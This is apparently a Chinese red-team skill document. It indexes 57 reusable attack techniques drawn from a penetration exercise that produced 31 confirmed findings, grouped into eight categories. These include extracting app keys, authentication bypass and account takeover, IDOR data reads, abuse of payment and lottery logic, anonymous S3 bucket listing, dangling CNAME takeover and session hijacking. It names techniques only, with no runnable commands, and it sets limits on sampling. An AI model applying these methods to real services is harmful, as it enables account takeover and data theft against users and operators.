本次演练从一份含 **31 个确认发现**的报告里抽出 **57 条可复用攻击原语**，按 8 类归档（每条固定四要素：**判据·数字 + 原命令逐字 + 机制 + 出处编号**）：

| 类 | 条数 | 覆盖内容 |
|---|---|---|
| A. App 取包与密钥提取 | 5 | debug 包优先、dex 内嵌 base64 config、管理前端 `VITE_KEY`/`VITE_IV`、Flutter Web 更易读、多产品线密钥交叉验证 |
| B. 域族发现与枚举 | 5 | 配置分发域密文离线解、`/check-line/list` 自举滚雪球、落地链读下一批域、外围线索字段、管理/文档路由「无此面」基线 |
| C. 加密层处理 | 5 | 密文识别、报错文本区分「只 b64」与「真加密」、`openssl` 一行构造请求体、密钥跨产品线复用判定、报错 oracle 判解析分支 |
| D. 认证绕过与账号接管 | 9 | 免注册铸号、`login/v2` 免密换 token、低熵 `oauthId` 接管、注册无验证码、客户端门伪造、v1/v2 版本降级、staging 优先、泄露密钥铸号、JWT→业务身份→SSO |
| E. 越权读数据 | 7 | `userInfo` 采信 `userId`、`/user/list` 模糊枚举、定向性对照、自增主键连续、无 token 的统一错误基线、业务参数无租户隔离、同洞多域族复现计法 |
| F. 业务逻辑与经济系统 | 8 | 抽奖缺次数与资格校验、用另一接口状态机举证、白嫖币买付费内容、消费流水二次证据、建单回显网关参数、回调 IP 白名单、能建单≠能拿权益、类型混淆 oracle |
| G. 云存储与配置分发 | 7 | 匿名 `ListBucket`、同桶多前端域复测、S3 V2 分页、nginx autoindex、离线解密还原拓扑、抢 debug 包、桶内文件名 keyspace |
| H. 其它可利用面 | 11 | CDN 缓存键不含 Cookie、MyBatis 异常回显、未鉴权 Swagger、反射型注入拼进 inline script、门边界分级、悬垂 CNAME 接管、运营后台族枚举、控制器基线 diff、边缘门控指纹、内部管理面同根暴露、Cookie 无 HttpOnly 升级为会话劫持 |

> **不可复用的是「具体取值」**：密钥字面值、桶名、域名字符串、业务参数数值、一次性阴性结论、环境工具习惯 —— 这些只属于本次样本，**换站必变**。可复用的只有「方法」。

---

## 相关技能

（按该技能库的分层，避免重复覆盖）

- **资产发现与语法** → 见测绘语法类技能（本技能的「语法扩散」只覆盖 VIP 场景的轴）
- **漏洞深挖手法（IDOR / 业务逻辑 / 越权）** → 见对应漏洞类 hunt 技能
- **隧道与内网（拿到 shell 之后）** → 见隧道与横向类技能
- **记分与留证（怎么算成果、证据分几级）** → 见记分与证据纪律类技能
- **数据要不要收** → 见数据价值判定（本技能的红线：**越权数据只抽样 3–5 条，不批量下载**）

---

## 判据样本（**样本，不是目标清单**）

> 本技能所有数字与判据来自 **2026-12-11** 一次完整演练。域名 / IP / 密钥在此仅作为**指纹与判据的出处**，供复现时对照，**不构成任何行动目标**。真实凭据、账号口令、我方 key 一律不收录。

- 入口站：`vip-13.example`（Web 面为跳转/内容壳）
- 后端域族样本：`<product>api.<domain>` 形态，含 `p1..p6`、`np1..np7`、`tst*`、`*admin*`、`*dl*` 前缀
- 传输密钥形态样本：`AES-192-CBC`，key = 24 字节 ASCII 字符串、iv = 16 字节 ASCII 字符串，请求体 = `base64(AES(JSON))`
- 云存储样本：`<bucket-name>`（`ap-east-1`），经两个前置域均可匿名 `ListBucket`，含 1000+ `*.apk` 与线路配置
- 战果量级：同入口下，Web 层 **0** 个 / App 后端层 **31** 个确认发现
